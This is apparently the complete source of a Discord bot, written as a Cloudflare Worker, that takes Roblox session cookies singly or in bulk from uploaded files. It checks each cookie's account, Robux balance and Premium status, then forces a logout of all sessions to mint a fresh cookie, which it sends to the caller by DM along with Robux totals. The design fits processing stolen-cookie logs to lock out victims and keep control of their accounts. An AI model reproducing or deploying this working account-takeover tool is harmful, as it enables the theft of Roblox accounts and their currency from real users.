export default {
  async fetch(request, env, ctx) {
    if (request.method !== "POST") return new Response("Method Not Allowed", { status: 405 });
    
    const signature = request.headers.get("X-Signature-Ed25519");
    const timestamp = request.headers.get("X-Signature-Timestamp");
    const body = await request.text();
    
    if (!signature || !timestamp) return new Response("Missing signature", { status: 401 });
    const isValid = await verifySignature(env.DISCORD_PUBLIC_KEY, signature, timestamp + body);
    if (!isValid) return new Response("Invalid signature", { status: 401 });

    const interaction = JSON.parse(body);

    if (interaction.type === 1) return Response.json({ type: 1 });

    if (interaction.type === 2) {
      const commandName = interaction.data.name;
      const userId = interaction.member?.user?.id || interaction.user.id;

      if (commandName === "reset") {
        const rawCookie = interaction.data.options.find(o => o.name === "cookie").value;
        const deferredResponse = Response.json({ type: 5 }); 
        ctx.waitUntil(handleReset(interaction, rawCookie, userId, env));
        return deferredResponse;
      }

      if (commandName === "check") {
        const fileOption = interaction.data.options.find(o => o.name === "file");
        if (!fileOption) return Response.json({ type: 4, data: { content: "Please provide a file.", flags: 64 } });
        
        const attachmentId = fileOption.value;
        const attachment = interaction.data.resolved?.attachments?.[attachmentId];
        
        if (!attachment) return Response.json({ type: 4, data: { content: "Could not resolve file.", flags: 64 } });

        const deferredResponse = Response.json({ type: 5, data: { flags: 64 } });
        ctx.waitUntil(handleCheck(interaction, attachment.url, userId, env));
        return deferredResponse;
      }

      return Response.json({ type: 4, data: { content: `Unknown command` } });
    }

    if (interaction.type === 3) {
      const customId = interaction.data.custom_id;
      const userId = interaction.member?.user?.id || interaction.user.id;
      
      if (customId === "copy_pc" || customId === "copy_mobile") {
        let cookie = "Cookie expired or not found.";
        let ownerId = "";
        
        try {
          if (env.BOT_KV) {
            cookie = await env.BOT_KV.get(`cookie_${interaction.message.id}`) || cookie;
            ownerId = await env.BOT_KV.get(`owner_${interaction.message.id}`) || "";
          }
        } catch(e) {}

        if (userId !== ownerId) {
          return Response.json({
            type: 4,
            data: { content: "❌ **You cannot copy this.** You didn't run this command.", flags: 64 }
          });
        }

        const formattedCookie = customId === "copy_pc" 
          ? `\`\`\`\n${cookie}\n\`\`\`` 
          : `\`${cookie}\``;

        return Response.json({
          type: 4,
          data: { content: formattedCookie, flags: 64 }
        });
      }
    }

    return Response.json({ type: 4, data: { content: "Unknown" } });
  }
};

async function handleReset(interaction, rawCookie, userId, env) {
  const token = env.DISCORD_TOKEN;
  const webhookUrl = `https://discord.com/api/v10/webhooks/${interaction.application_id}/${interaction.token}/messages/@original`;

  try {
    await updateDiscord(webhookUrl, token, buildEmbed("**Step 1: Getting CSRF Token...**"));
    
    const cleanCookie = extractCookieFromString(rawCookie);
    const resetResult = await performRobloxReset(cleanCookie, webhookUrl, token);

    if (resetResult.success) {
      return await sendResetSuccess(webhookUrl, token, resetResult.cookie, env, userId);
    } else {
      throw new Error(resetResult.error);
    }
  } catch (e) {
    await updateDiscord(webhookUrl, token, buildEmbed(`**Reset Error**\n────\n**⭑ ${e.message.slice(0, 500)}**`));
  }
}

async function handleCheck(interaction, fileUrl, userId, env) {
  const token = env.DISCORD_TOKEN;
  const webhookUrl = `https://discord.com/api/v10/webhooks/${interaction.application_id}/${interaction.token}/messages/@original`;
  const startTime = Date.now();

  try {
    await updateDiscord(webhookUrl, token, buildEmbed("**Downloading file...**"));

    const fileRes = await fetch(fileUrl);
    if (!fileRes.ok) throw new Error("Failed to download file.");
    const fileContent = await fileRes.text();

    const cookies = extractCookies(fileContent);
    if (cookies.length === 0) throw new Error("No cookies found in file.");

    await updateDiscord(webhookUrl, token, buildEmbed(`**Validating & Resetting ${cookies.length} cookie(s)...**`));

    let validCount = 0;
    let invalidCount = 0;
    let totalRobux = 0;
    let totalPremium = 0;
    const outputLines = [];

    const dmChannel = await createDM(userId, token);
    if (!dmChannel) throw new Error("Could not open DMs.");

    for (const rawCookie of cookies) {
      const cleanCookie = extractCookieFromString(rawCookie);
      
      const accountInfo = await fetchAccountInfo(cleanCookie);
      if (!accountInfo.valid) {
        invalidCount++;
        outputLines.push(`COOKIE INVALID - ${accountInfo.error}`);
        continue;
      }

      const resetResult = await performRobloxReset(cleanCookie, null, null);
      if (!resetResult.success) {
        invalidCount++;
        outputLines.push(`COOKIE VALID BUT RESET FAILED - ${accountInfo.username}`);
        outputLines.push(`Error: ${resetResult.error}\n`);
        continue;
      }

      validCount++;
      totalRobux += accountInfo.robux;
      if (accountInfo.premium) totalPremium++;

      const finalCookie = resetResult.cookie;

      const dmEmbed = {
        color: 0xFFFFFF,
        description: `**✧ Cookie Valid!**\n────\n**⭑ Username: ${accountInfo.username}**\n**⭑ Robux: ${accountInfo.robux}**\n**⭑ Premium: ${accountInfo.premium ? 'Yes' : 'No'}**\n\n\`\`\`\n${finalCookie}\n\`\`\``,
        image: { url: "https://i.imgur.com/UNfDOq9.gif" }
      };
      await sendDM(dmChannel, token, { embeds: [dmEmbed] });

      outputLines.push(`COOKIE #${validCount} - ${accountInfo.username}`);
      outputLines.push(`Username: ${accountInfo.username}`);
      outputLines.push(`User ID: ${accountInfo.userId}`);
      outputLines.push(`Robux: ${accountInfo.robux}`);
      outputLines.push(`Cookie: ${finalCookie}`);
      outputLines.push('');
    }

    const elapsedSeconds = ((Date.now() - startTime) / 1000).toFixed(1);
    const now = new Date().toISOString().replace('T', ' ').slice(0, 19);
    
    const allOutput = [
      `VALID COOKIES - ${validCount} cookies`,
      '========================================',
      `Generated: ${now} UTC`,
      '========================================',
      '===============',
      'Total Summary :',
      `Total Robux : ${totalRobux}`,
      `Premium : ${totalPremium}`,
      `Time Checked : ${elapsedSeconds}s`,
      '===============',
      '',
      ...outputLines
    ].join('\n').trim();

    const summaryEmbed = {
      color: 0xFFFFFF,
      description: `**✧ Results**\n────\n**⭑ Total Cookies: ${cookies.length}**\n**⭑ Valid: ${validCount}**\n**⭑ Invalid: ${invalidCount}**\n**⭑ Total Robux: ${totalRobux.toLocaleString()}**\n**⭑ Time: ${elapsedSeconds}s**`,
      image: { url: "https://i.imgur.com/UNfDOq9.gif" }
    };

    await sendDMFile(dmChannel, token, summaryEmbed, allOutput, 'razor_result.txt');
    await updateDiscord(webhookUrl, token, buildEmbed("**✅ Results sent to your DMs.**"));

  } catch (e) {
    await updateDiscord(webhookUrl, token, buildEmbed(`**Check Error**\n────\n**⭑ ${e.message.slice(0, 500)}**`));
  }
}

async function fetchAccountInfo(cookie) {
  try {
    const headers = {
      "Cookie": `.ROBLOSECURITY=_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_${cookie}`,
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
      "Accept": "application/json",
      "Accept-Language": "en-US,en;q=0.9",
      "Sec-Ch-Ua": '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
      "Sec-Ch-Ua-Mobile": "?0",
      "Sec-Ch-Ua-Platform": '"Windows"',
      "Sec-Fetch-Dest": "empty",
      "Sec-Fetch-Mode": "cors",
      "Sec-Fetch-Site": "same-site"
    };

    const userRes = await fetchWithTimeout("https://users.roblox.com/v1/users/authenticated", { headers }, 10000);
    if (userRes.status === 401) return { valid: false, error: "Unauthorized (IP Locked/Invalid)" };
    if (!userRes.ok) return { valid: false, error: `Status ${userRes.status}` };

    const user = await userRes.json();
    const userId = user.id;
    const username = user.name;

    let robux = 0;
    let premium = false;

    try {
      const robuxRes = await fetchWithTimeout(`https://economy.roblox.com/v1/users/${userId}/currency`, { headers }, 10000);
      if (robuxRes.ok) robux = (await robuxRes.json()).robux || 0;
      
      const premRes = await fetchWithTimeout(`https://premiumfeatures.roblox.com/v1/users/${userId}/validate-membership`, { headers }, 10000);
      if (premRes.ok) premium = await premRes.json();
    } catch(e) {}

    return { valid: true, userId, username, robux, premium };
  } catch (e) {
    return { valid: false, error: e.message };
  }
}

async function performRobloxReset(cookie, webhookUrl, token) {
  const baseHeaders = {
    "Cookie": `.ROBLOSECURITY=_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_${cookie}`,
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Origin": "https://www.roblox.com",
    "Referer": "https://www.roblox.com/",
    "Content-Type": "application/json",
    "Accept": "application/json",
    "Accept-Language": "en-US,en;q=0.9",
    "Sec-Ch-Ua": '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
    "Sec-Ch-Ua-Mobile": "?0",
    "Sec-Ch-Ua-Platform": '"Windows"',
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-site"
  };

  try {
    let csrfRes = await fetchWithTimeout("https://auth.roblox.com/v2/logout", { method: "POST", headers: baseHeaders }, 15000);
    let csrfToken = csrfRes.headers.get("x-csrf-token");

    if (!csrfToken) {
      const bodyText = await csrfRes.text();
      return { success: false, error: `No CSRF (Status: ${csrfRes.status}). Body: ${bodyText.slice(0, 200)}` };
    }

    if (webhookUrl && token) {
      await updateDiscord(webhookUrl, token, buildEmbed("**Step 2: Killing all sessions...**"));
    }

    let resetRes = await fetchWithTimeout("https://auth.roblox.com/v2/logoutfromallsessionsandreauthenticate", {
      method: "POST",
      headers: { ...baseHeaders, "x-csrf-token": csrfToken },
      body: "{}"
    }, 15000);

    if (resetRes.status === 403) {
      const newCsrf = resetRes.headers.get("x-csrf-token");
      if (newCsrf) {
        resetRes = await fetchWithTimeout("https://auth.roblox.com/v2/logoutfromallsessionsandreauthenticate", {
          method: "POST",
          headers: { ...baseHeaders, "x-csrf-token": newCsrf },
          body: "{}"
        }, 15000);
      }
    }

    if (resetRes.ok) {
      const setCookie = resetRes.headers.get("set-cookie");
      if (setCookie) {
        const match = setCookie.match(/\.ROBLOSECURITY=([^;]+)/);
        if (match) {
          let newCookie = match[1];
          const caeIdx = newCookie.indexOf("CAE");
          if (caeIdx !== -1) newCookie = newCookie.substring(caeIdx);
          return { success: true, cookie: newCookie };
        }
      }
      return { success: false, error: "Status OK but no cookie found." };
    }
    
    const errorText = await resetRes.text();
    return { success: false, error: `Roblox Status: ${resetRes.status}. Body: ${errorText.slice(0, 200)}` };
  } catch (e) {
    return { success: false, error: `Fetch Timeout/Error: ${e.message}` };
  }
}

async function fetchWithTimeout(url, options, timeoutMs) {
  const controller = new AbortController();
  const timeout = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const response = await fetch(url, { ...options, signal: controller.signal });
    clearTimeout(timeout);
    return response;
  } catch (error) {
    clearTimeout(timeout);
    throw error;
  }
}

function extractCookieFromString(raw) {
  const trimmed = raw.trim();
  const fullMatch = trimmed.match(/_\|WARNING:-DO-NOT-SHARE-THIS\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|_(CAEQ[A-Za-z0-9._\-+=\/]+)/);
  if (fullMatch) return fullMatch[1];
  const bareMatch = trimmed.match(/^CAEQ[A-Za-z0-9._\-+=\/]+$/);
  if (bareMatch) return bareMatch[0];
  const caeIndex = trimmed.indexOf("CAE");
  if (caeIndex !== -1) return trimmed.substring(caeIndex);
  return trimmed;
}

function extractCookies(text) {
  const FULL_COOKIE_RE = /_\|WARNING:-DO-NOT-SHARE-THIS\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|_CAEQ[A-Za-z0-9._\-+=\/]+/g;
  const BARE_COOKIE_RE = /CAEQ[A-Za-z0-9._\-+=\/]{50,}/g;
  const fullMatches = [...text.matchAll(FULL_COOKIE_RE)].map((m) => m[0]);
  const fullBareValues = new Set(fullMatches.map((m) => m.slice(m.indexOf('|_CAEQ') + 2)));
  const bareMatches = [...text.matchAll(BARE_COOKIE_RE)].map((m) => m[0]).filter((v) => !fullBareValues.has(v));
  const seen = new Set();
  const result = [];
  for (const full of fullMatches) {
    const bare = full.slice(full.indexOf('|_CAEQ') + 2);
    if (!seen.has(bare)) { seen.add(bare); result.push(full); }
  }
  for (const bare of bareMatches) {
    if (!seen.has(bare)) { seen.add(bare); result.push(bare); }
  }
  return result;
}

async function updateDiscord(url, token, embed) {
  await fetch(url, {
    method: "PATCH",
    headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
    body: JSON.stringify({ embeds: [embed] })
  });
}

async function sendResetSuccess(url, token, newCookie, env, ownerId) {
  const successEmbed = {
    color: 0xFFFFFF,
    description: "**✧ Session Killed!**\n**────**\n**⭑ New Session Created!**\n**⭑ Old session destroyed.**\n**⭑ Your credentials were not logged.**",
    image: { url: "https://i.imgur.com/UNfDOq9.gif" }
  };

  const components = [{
    type: 1,
    components: [
      { type: 2, style: 2, label: "Copy PC", custom_id: "copy_pc" },
      { type: 2, style: 2, label: "Copy Mobile", custom_id: "copy_mobile" }
    ]
  }];

  const msgRes = await fetch(url, {
    method: "PATCH",
    headers: { "Content-Type": "application/json", "Authorization": `Bot ${token}` },
    body: JSON.stringify({ embeds: [successEmbed], components: components })
  });

  if (env.BOT_KV && msgRes.ok) {
    try {
      const msgData = await msgRes.json();
      await env.BOT_KV.put(`cookie_${msgData.id}`, newCookie, { expirationTtl: 3600 });
      await env.BOT_KV.put(`owner_${msgData.id}`, ownerId, { expirationTtl: 3600 });
    } catch (e) {}
  }
}

function buildEmbed(description) {
  return {
    color: 0xFFFFFF,
    description: description,
    image: { url: "https://i.imgur.com/UNfDOq9.gif" }
  };
}

async function createDM(userId, token) {
  const res = await fetch("https://discord.com/api/v10/users/@me/channels", {
    method: "POST",
    headers: { "Authorization": `Bot ${token}`, "Content-Type": "application/json" },
    body: JSON.stringify({ recipient_id: userId })
  });
  if (!res.ok) return null;
  return (await res.json()).id;
}

async function sendDM(channelId, token, payload) {
  await fetch(`https://discord.com/api/v10/channels/${channelId}/messages`, {
    method: "POST",
    headers: { "Authorization": `Bot ${token}`, "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });
}

async function sendDMFile(channelId, token, embed, textContent, fileName) {
  const formData = new FormData();
  formData.append("payload_json", JSON.stringify({ embeds: [embed] }));
  const blob = new Blob([textContent], { type: "text/plain" });
  formData.append("files[0]", blob, fileName);

  await fetch(`https://discord.com/api/v10/channels/${channelId}/messages`, {
    method: "POST",
    headers: { "Authorization": `Bot ${token}` },
    body: formData
  });
}

async function verifySignature(publicKey, signature, message) {
  const encoder = new TextEncoder();
  const key = await crypto.subtle.importKey("raw", hexToUint8Array(publicKey), { name: "Ed25519", namedCurve: "Ed25519" }, false, ["verify"]);
  return crypto.subtle.verify("Ed25519", key, hexToUint8Array(signature), encoder.encode(message));
}

function hexToUint8Array(hex) {
  const bytes = new Uint8Array(hex.length / 2);
  for (let i = 0; i < hex.length; i += 2) bytes[i / 2] = parseInt(hex.substr(i, 2), 16);
  return bytes;
}
